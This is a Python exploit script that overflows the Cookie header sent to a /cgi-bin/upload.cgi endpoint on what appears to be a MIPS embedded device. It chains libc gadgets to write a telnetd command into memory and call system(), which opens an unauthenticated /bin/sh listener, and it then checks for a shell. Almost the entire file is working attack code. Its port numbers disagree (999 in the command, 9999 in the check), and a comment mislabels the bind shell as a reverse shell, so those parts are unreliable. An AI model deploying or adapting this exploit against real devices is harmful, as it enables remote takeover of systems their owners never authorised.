import socket
import struct

TARGET = '127.0.0.1'
PORT = 20080

# ---- Addresses (libc base 0x2AAAB000) ----
GADGET       = 0x2AB22570  # libc + 0x77570  (pthread_cond_timedwait epilogue)
CLEARENV     = 0x2AB2B2DC  # libc + 0x802DC  (getpid — harmless, no side effects)
SYSTEM       = 0x2AB053F8  # libc + 0x5A3F8   (system)
STORE_GADGET = 0x2AACE088  # libc + 0x23088  (sw $s2, 0($s1); reload s1/s2/ra; sp+=0x28)
BSS          = 0x2AB4E070  # libc + 0xA3070  (libc .bss deep, writable, zero-guaranteed)
ENVIRON      = 0x2AB4E6F0  # libc + 0xA36F0  (&environ pointer in BSS)
NULL_BSS     = 0x2AB4E0A0  # libc + 0xA30A0  (BSS area confirmed all zeros)

# ---- Command (36 bytes = 9 stores, no nulls, all bytes >= 0x20) ----
# Stored to BSS via store gadget, BSS zero-padded → auto null-terminated
# Trailing spaces pad last word to avoid null bytes (environ=0 → must use full path)
#
# "/usr/sbin/telnetd -p999 -l /bin/sh  " → reverse shell on port 999
CMD_WORD1 = 0x7273752F  # "/usr" (2F 75 73 72)
CMD_WORD2 = 0x6962732F  # "/sbi" (2F 73 62 69)
CMD_WORD3 = 0x65742F6E  # "n/te" (6E 2F 74 65)
CMD_WORD4 = 0x74656E6C  # "lnet" (6C 6E 65 74)
CMD_WORD5 = 0x702D2064  # "d -p" (64 20 2D 70)
CMD_WORD6 = 0x20393939  # "999 " (39 39 39 20)
CMD_WORD7 = 0x2F206C2D  # "-l /" (2D 6C 20 2F)
CMD_WORD8 = 0x2F6E6962  # "bin/" (62 69 6E 2F)
CMD_WORD9 = 0x20206873  # "sh  " (73 68 20 20)

# ---- Payload Layout ----
# env_ = base of Cookie value on stack ("token=" start)
# After overflow: $sp = env_ + 0x158 at gadget entry
#
# Chain: getpid → Store1..Store9 → Store10(environ fix) → system()
# 10 store frames × 0x28 = 0x190, getpid frame = 0x70, total = 0x200
# System frame at env_ + 0x358

p  = b''
# [0x000-0x005] Cookie prefix "token="
p += b'token='
# [0x006-0x153] Overflow → overwrite saved ra at 0x154
p += b'A' * 334
# [0x154-0x157] $ra → GADGET
p += struct.pack('<I', GADGET)
# [0x158-0x17B] Padding (saved regs / locals)
p += b'A' * 36

# ========== Frame 1: getpid() (harmless no-op, sets up s1/s2) ==========
# $sp = env_ + 0x158
# GADGET reads: sp+0x24=$t9, sp+0x30=$a0
# GADGET epilogue: sp+0x48-0x6C=s0-s7,fp, sp+0x70=ra
p += struct.pack('<I', CLEARENV)   # 0x17C  $t9 → getpid (harmless)
p += b'A' * 8                      # 0x180
p += b'A' * 4                      # 0x188  $a0 (ignored)
p += b'A' * 20                     # 0x18C
p += b'AAAA'                       # 0x1A0  $s0
p += struct.pack('<I', BSS + 0)    # 0x1A4  $s1 → first write addr
p += struct.pack('<I', CMD_WORD1)  # 0x1A8  $s2 → first write value
p += b'AAAA'                       # 0x1AC  $s3
p += b'AAAA'                       # 0x1B0  $s4
p += b'AAAA'                       # 0x1B4  $s5
p += b'AAAA'                       # 0x1B8  $s6
p += b'AAAA'                       # 0x1BC  $s7
p += b'AAAA'                       # 0x1C0  $fp
p += struct.pack('<I', STORE_GADGET)  # 0x1C4  $ra → store chain
# ↑ getpid returns → sp = env_ + 0x1C8

# ========== Store 1: sw CMD_WORD1 → BSS+0 ("/usr") ==========
# $sp = env_ + 0x1C8
p += b'A' * 24                     # 0x1C8-0x1DF  padding
p += b'AAAA'                       # 0x1E0  $s0
p += struct.pack('<I', BSS + 4)    # 0x1E4  $s1 → NEXT: BSS+4
p += struct.pack('<I', CMD_WORD2)  # 0x1E8  $s2 → NEXT: CMD_WORD2
p += struct.pack('<I', STORE_GADGET)  # 0x1EC  $ra → next store
# ↑ sp += 0x28 → env_ + 0x1F0

# ========== Store 2: sw CMD_WORD2 → BSS+4 ("/sbi") ==========
# $sp = env_ + 0x1F0
p += b'A' * 24                     # 0x1F0-0x207
p += b'AAAA'                       # 0x208  $s0
p += struct.pack('<I', BSS + 8)    # 0x20C  $s1 → NEXT: BSS+8
p += struct.pack('<I', CMD_WORD3)  # 0x210  $s2 → NEXT: CMD_WORD3
p += struct.pack('<I', STORE_GADGET)  # 0x214  $ra → next store
# ↑ sp += 0x28 → env_ + 0x218

# ========== Store 3: sw CMD_WORD3 → BSS+8 ("n/te") ==========
# $sp = env_ + 0x218
p += b'A' * 24                     # 0x218-0x22F
p += b'AAAA'                       # 0x230  $s0
p += struct.pack('<I', BSS + 12)   # 0x234  $s1 → NEXT: BSS+12
p += struct.pack('<I', CMD_WORD4)  # 0x238  $s2 → NEXT: CMD_WORD4
p += struct.pack('<I', STORE_GADGET)  # 0x23C  $ra → next store
# ↑ sp += 0x28 → env_ + 0x240

# ========== Store 4: sw CMD_WORD4 → BSS+12 ("lnet") ==========
# $sp = env_ + 0x240
p += b'A' * 24                     # 0x240-0x257
p += b'AAAA'                       # 0x258  $s0
p += struct.pack('<I', BSS + 16)   # 0x25C  $s1 → NEXT: BSS+16
p += struct.pack('<I', CMD_WORD5)  # 0x260  $s2 → NEXT: CMD_WORD5
p += struct.pack('<I', STORE_GADGET)  # 0x264  $ra → next store
# ↑ sp += 0x28 → env_ + 0x268

# ========== Store 5: sw CMD_WORD5 → BSS+16 ("d -p") ==========
# $sp = env_ + 0x268
p += b'A' * 24                     # 0x268-0x27F
p += b'AAAA'                       # 0x280  $s0
p += struct.pack('<I', BSS + 20)   # 0x284  $s1 → NEXT: BSS+20
p += struct.pack('<I', CMD_WORD6)  # 0x288  $s2 → NEXT: CMD_WORD6
p += struct.pack('<I', STORE_GADGET)  # 0x28C  $ra → next store
# ↑ sp += 0x28 → env_ + 0x290

# ========== Store 6: sw CMD_WORD6 → BSS+20 ("999 ") ==========
# $sp = env_ + 0x290
p += b'A' * 24                     # 0x290-0x2A7
p += b'AAAA'                       # 0x2A8  $s0
p += struct.pack('<I', BSS + 24)   # 0x2AC  $s1 → NEXT: BSS+24
p += struct.pack('<I', CMD_WORD7)  # 0x2B0  $s2 → NEXT: CMD_WORD7
p += struct.pack('<I', STORE_GADGET)  # 0x2B4  $ra → next store
# ↑ sp += 0x28 → env_ + 0x2B8

# ========== Store 7: sw CMD_WORD7 → BSS+24 ("-l /") ==========
# $sp = env_ + 0x2B8
p += b'A' * 24                     # 0x2B8-0x2CF
p += b'AAAA'                       # 0x2D0  $s0
p += struct.pack('<I', BSS + 28)   # 0x2D4  $s1 → NEXT: BSS+28
p += struct.pack('<I', CMD_WORD8)  # 0x2D8  $s2 → NEXT: CMD_WORD8
p += struct.pack('<I', STORE_GADGET)  # 0x2DC  $ra → next store
# ↑ sp += 0x28 → env_ + 0x2E0

# ========== Store 8: sw CMD_WORD8 → BSS+28 ("bin/") ==========
# $sp = env_ + 0x2E0
p += b'A' * 24                     # 0x2E0-0x2F7
p += b'AAAA'                       # 0x2F8  $s0
p += struct.pack('<I', BSS + 32)   # 0x2FC  $s1 → NEXT: BSS+32
p += struct.pack('<I', CMD_WORD9)  # 0x300  $s2 → NEXT: CMD_WORD9
p += struct.pack('<I', STORE_GADGET)  # 0x304  $ra → next store
# ↑ sp += 0x28 → env_ + 0x308

# ========== Store 9: sw CMD_WORD9 → BSS+32 ("sh  ") ==========
# $sp = env_ + 0x308
p += b'A' * 24                     # 0x308-0x31F
p += b'AAAA'                       # 0x320  $s0
p += struct.pack('<I', ENVIRON)    # 0x324  $s1 → &environ
p += struct.pack('<I', NULL_BSS)   # 0x328  $s2 → zero-BSS address
p += struct.pack('<I', STORE_GADGET)  # 0x32C  $ra → Store 10
# ↑ sp += 0x28 → env_ + 0x330

# ========== Store 10: sw NULL_BSS → [ENVIRON] ==========
# Writes NULL_BSS to &environ → environ now points to all-zero BSS
# $sp = env_ + 0x330
p += b'A' * 24                     # 0x330-0x347
p += b'AAAA'                       # 0x348  $s0
p += b'AAAA'                       # 0x34C  $s1 (unused)
p += b'AAAA'                       # 0x350  $s2 (unused)
p += struct.pack('<I', GADGET)     # 0x354  $ra → GADGET for system()
# ↑ sp += 0x28 → env_ + 0x358

# ========== System Frame: system(BSS) ==========
# $sp = env_ + 0x358
# GADGET reads: sp+0x24=$t9, sp+0x30=$a0
p += b'A' * 36                     # 0x358-0x37B  padding to sp+0x24
p += struct.pack('<I', SYSTEM)     # 0x37C  $t9 → system
p += b'A' * 8                      # 0x380-0x387
p += struct.pack('<I', BSS)        # 0x388  $a0 → cmd string at BSS
p += b'A' * 20                     # 0x38C-0x39F
p += b'AAAA'                       # 0x3A0  $s0
p += b'AAAA'                       # 0x3A4  $s1
p += b'AAAA'                       # 0x3A8  $s2
p += b'AAAA'                       # 0x3AC  $s3
p += b'AAAA'                       # 0x3B0  $s4
p += b'AAAA'                       # 0x3B4  $s5
p += b'AAAA'                       # 0x3B8  $s6
p += b'AAAA'                       # 0x3BC  $s7
p += b'AAAA'                       # 0x3C0  $fp
p += b'AAAA'                       # 0x3C4  $ra (epilogue cleanup, unused)

# ---- Verify ----
BAD = False
for off, b in enumerate(p):
    if b < 0x20:
        print(f'[!] BAD BYTE 0x{b:02X} at offset {off} (0x{off:X})')
        BAD = True
if not BAD:
    print('[+] All bytes pass HTTP header value validation (>= 0x20)!')

print(f'[*] Payload size: {len(p)} bytes')
print(f'[*] GADGET   = 0x{GADGET:08X}')
print(f'[*] NOOP     = 0x{CLEARENV:08X}  (getpid, harmless)')
print(f'[*] SYSTEM   = 0x{SYSTEM:08X}')
print(f'[*] STORE    = 0x{STORE_GADGET:08X}')
print(f'[*] BSS      = 0x{BSS:08X}')
print(f'[*] CMD: /usr/sbin/telnetd -p999 -l /bin/sh')

# ---- Send ----
request = (
    b'GET /cgi-bin/upload.cgi HTTP/1.1\r\n'
    b'Host: 127.0.0.1\r\n'
    b'Cookie: ' + p + b'\r\n'
    b'Connection: close\r\n'
    b'\r\n'
)

print(f'[*] Sending {len(request)} bytes...')

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(5)
try:
    sock.connect((TARGET, PORT))
    sock.sendall(request)
    resp = sock.recv(4096)
    status_line = resp.split(b'\r\n')[0].decode(errors='replace')
    print(f'[*] Status: {status_line}')
except Exception as e:
    print(f'[-] Error: {e}')
finally:
    sock.close()

import time
time.sleep(1)
print('[*] Trying telnet 127.0.0.1:9999...')
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect(('127.0.0.1', 9999))
    s.sendall(b'id\n')
    resp = s.recv(1024)
    print(f'[+] SHELL: {resp.decode(errors="replace")}')
    s.close()
except Exception as e:
    print(f'[-] Shell check: {e}')
